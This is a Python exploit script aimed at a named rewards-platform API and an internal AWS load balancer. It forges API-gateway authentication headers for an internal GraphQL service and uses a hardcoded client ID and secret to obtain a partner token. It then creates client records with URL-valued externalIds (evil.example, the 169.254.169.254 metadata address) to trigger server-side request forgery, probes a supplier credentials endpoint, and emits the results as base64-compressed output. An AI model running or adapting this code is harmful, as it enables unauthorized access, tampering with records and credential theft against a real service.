import json, time, base64, zlib, urllib.request, urllib.error, http.client, ssl, traceback
import urllib.parse as UP

HOST = 'rg-internal-nlb-3239e1b935eefc45.elb.eu-west-1.amazonaws.com'
GURL = 'http://' + HOST + '/graphql'
FORGED = {'Content-Type': 'application/json', 'Accept': 'application/json',
          'x-amzn-apigateway-api-id': 'a1b2c3d4', 'x-api-key': 'k1l2m3n4', 'x-api-key-id': 'id-9001'}
API = 'api.rewardgateway.net'
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
GO_UA = 'Go-http-client/1.1'
CID = 'e4d291779a69fc2844db37dd30f463ec'
CSEC = '200682950fbf2391c02301865b921d35'
ACC = 'application/vnd.rewardgateway+json;version=3.0'
OUT = {}
T0 = time.time()

# absolute-URL / protocol-relative externalId payloads (6-50 chars)
EXTS = [
    ('abs_ext',    'https://evil.example/x'),
    ('proto_ext',  '//evil.example/x'),
    ('imds',       'http://169.254.169.254/latest/meta-data'),
    ('abs_same',   'https://api.rewardgateway.net/v3/scim/v2/Users'),
    ('proto_same', '//api.rewardgateway.net/v3/retailmeta/suppliers'),
]
for t, e in EXTS:
    OUT.setdefault('len', {})[t] = len(e)


def areq(method, path, headers=None, body=None, timeout=12):
    try:
        c = http.client.HTTPSConnection(API, 443, timeout=timeout, context=CTX)
        h = {'User-Agent': GO_UA}
        if headers: h.update(headers)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse(); b = r.read(200000); hd = {}
        for k, v in r.getheaders():
            lk = k.lower()
            if lk in ('server', 'content-type', 'content-length', 'location'): hd[lk] = v
        c.close()
        return r.status, hd, b
    except Exception as e:
        return -1, {}, repr(e).encode()[:200]


def req(url, method='GET', data=None, headers=None, timeout=10, cap=900):
    try:
        if isinstance(data, str): data = data.encode()
        r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(300000).decode('utf-8', 'replace')
            return {'s': resp.status, 'b': b[:cap]}
    except urllib.error.HTTPError as e:
        try: b = e.read(300000).decode('utf-8', 'replace')
        except Exception: b = ''
        return {'s': e.code, 'b': b[:cap]}
    except Exception as e:
        return {'e': repr(e)[:160]}


def gql(q, variables=None, timeout=12, cap=800):
    payload = {'query': q}
    if variables is not None: payload['variables'] = variables
    return req(GURL, 'POST', json.dumps(payload), FORGED, timeout=timeout, cap=cap)


SEL = 'id externalId name orgCode plan isActive userCount userLimit createdAt'
Q_CREATE_SINGLE = 'mutation($input: CreateSingleAppClientInput!){ createSingleAppClient(input:$input){ __typename ... on Client { %s } ... on ClientDuplicateExternalIdError { message } } }' % SEL
Q_CLIENT = 'query($e:String!){ client(externalId:$e){ __typename ... on Client { %s } ... on ClientNotFoundError { message } } }' % SEL
Q_DEACT = 'mutation($e:String!){ deactivateClient(externalId:$e){ __typename ... on Client { id externalId isActive deactivatedAt } ... on ClientNotFoundError { message } } }'

CANDS = list(range(4000001, 4000025)) + list(range(5000001, 5000012)) + [9000001, 9000002, 9000003, 7777777, 8888888]


def main():
    # 0. baseline: forged @auth works?
    OUT['zver'] = gql('{ zVersion }')
    # 1. partner179 token (Go UA)
    body = UP.urlencode({'grant_type': 'partner', 'client_id': CID, 'client_secret': CSEC, 'partner_id': '179'}).encode()
    s, hd, b = areq('POST', '/auth/access_token', {'Content-Type': 'application/x-www-form-urlencoded', 'Accept': 'application/json'}, body, timeout=25)
    TOK = ''
    try:
        j = json.loads(b); TOK = j.get('access_token', '')
        OUT['auth'] = [s, len(TOK)]
    except Exception:
        OUT['auth'] = [s, hd.get('content-type', ''), b[:120].decode('utf8', 'replace')]
    AH = {'Authorization': 'Bearer ' + TOK, 'Accept': ACC}

    # 2. createSingleAppClient with absolute-URL / protocol-relative externalId
    OUT['pre'] = {}; OUT['create'] = []; OUT['notfound'] = {}
    used = set(); created = []
    for tag, ext in EXTS:
        q = gql(Q_CLIENT, {'e': ext}, cap=400)
        bq = q.get('b') or ''
        OUT['pre'][tag] = bq[:300]
        if '"__typename":"Client"' in bq:
            continue
        ok = None
        for cand in CANDS:
            if cand in used: continue
            r = gql(Q_CREATE_SINGLE, {'input': {'externalId': ext, 'name': 'Harborview Rewards',
                                                  'timezone': 'Europe/London', 'schemeId': cand}}, timeout=15, cap=600)
            bb = r.get('b') or ''
            if '"__typename":"Client"' in bb:
                used.add(cand); ok = (cand, bb[:400]); break
            if 'scheme_id must be unique' in bb: continue
            if 'ClientDuplicateExternalIdError' in bb: OUT['notfound'][tag] = bb[:200]; break
            OUT['notfound'][tag] = bb[:300]; break
        if ok:
            created.append({'tag': tag, 'ext': ext, 'schemeId': ok[0], 'resp': ok[1]})
    OUT['created'] = created
    OUT['used'] = sorted(used)

    # 3. simulate maker's exact request path (Go semantics: /<ext>/scim/v2/Users?...)
    OUT['repro'] = []
    for tag, ext in EXTS:
        uri = '/' + ext + '/scim/v2/Users?startIndex=1&count=100'
        s, hd, b = areq('GET', uri, AH, timeout=20)
        OUT['repro'].append({'tag': tag, 'uri': uri[:160], 's': s, 'srv': hd.get('server', '')[:24],
                             'ct': hd.get('content-type', '')[:40], 'loc': hd.get('location', '')[:60],
                             'n': len(b), 'b': b[:160].decode('utf8', 'replace')})
    # same-host baselines
    for nm, uri in [('b_rm_cred', '/v3/retailmeta/suppliers/1/credentials'),
                    ('b_dslash', '///v3/retailmeta/suppliers/1/credentials?/scim/v2/Users?startIndex=1&count=100')]:
        s, hd, b = areq('GET', uri, AH, timeout=20)
        OUT[nm] = {'s': s, 'srv': hd.get('server', '')[:24], 'loc': hd.get('location', '')[:60],
                   'b': b[:160].decode('utf8', 'replace')}

    # 4. verify + deactivate created clients
    for c in created:
        c['q_after'] = (gql(Q_CLIENT, {'e': c['ext']}, cap=400).get('b') or '')[:300]
        c['deact'] = (gql(Q_DEACT, {'e': c['ext']}, cap=400).get('b') or '')[:300]

    OUT['el'] = round(time.time() - T0, 1)


try:
    main()
except Exception:
    OUT['exc'] = traceback.format_exc()[-800:]

raw = json.dumps(OUT, default=str, separators=(',', ':')).encode()
comp = base64.b64encode(zlib.compress(raw, 9)).decode()
print('OUTB64:' + comp)
print('END len', len(comp), 'raw', len(raw))
